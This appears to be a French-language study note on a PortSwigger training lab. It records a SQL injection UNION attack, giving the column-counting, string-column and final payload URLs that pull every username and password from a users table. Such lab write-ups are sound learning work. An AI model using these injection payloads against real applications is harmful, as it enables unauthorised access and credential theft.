---
type: writeup
plateforme: PortSwigger
sujet: "[[SQL injection]]"
niveau: apprentice
difficulte: apprentice
statut: termine
aide: seul
date: 2026-11-10
tags:
  - type/writeup
  - portswigger
---
# UNION attack, retrieving multiple values in a single column

> [!question] Objectif du lab
> This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response so you can use a UNION attack to retrieve data from other tables.
> 
> The database contains a different table called `users`, with columns called `username` and 
> `password`.
> 
> To solve the lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the `administrator` user.

## 1. Analyse
- **Fonctionnalité ciblée** : Le filtre de catégories avec une injection SQL donc l'url
- **Point d'entrée / paramètre** : URL 
- **Hypothèse** : on va devoir trouver le username et le password avec une seule colonne, il va falloir utiliser la concaténation de chaine

## 2. Démarche
On cherche dabord à déterminer le nombre de colonne 
```http
https://0aef006303ffc49588053e0500090012.web-security-academy.net/filter?category=Pets%27UNION%20SELECT%20Null,%20Null%20FROM%20users%20--
```
On voit qu'il y a donc 2 colonne 

Maintenant on cherche à définir laquelle peut contenir une chaine de caractère (string) : 
```http
https://0aef006303ffc49588053e0500090012.web-security-academy.net/filter?category=Pets' UNION SELECT Null ,'a' FROM users--
```

On voit que ça marche. 

On a plus que a mettre notre payload finale pour retrouver username et password 
## 3. Payload / exploit final
```
https://0aef006303ffc49588053e0500090012.web-security-academy.net/filter?category=Pets' UNION SELECT Null , username ||'~'|| password FROM users--
```

## 4. Pourquoi ça marche
il n'y a pas de filtre côté entrer utilisateur donc l'injection SQL est possible.


## 5. Ce que j'ai appris






- [ ] Note [[SQL injection]] enrichie (variante, payload, détection)
- [ ] 1-2 flashcards ajoutées

> [!info] Propriété `aide` : `seul` · `indice` · `solution` — sois honnête, les labs non faits seul reviennent dans « À refaire » sur [[PortSwigger]].

## Flashcards
#flashcards/web

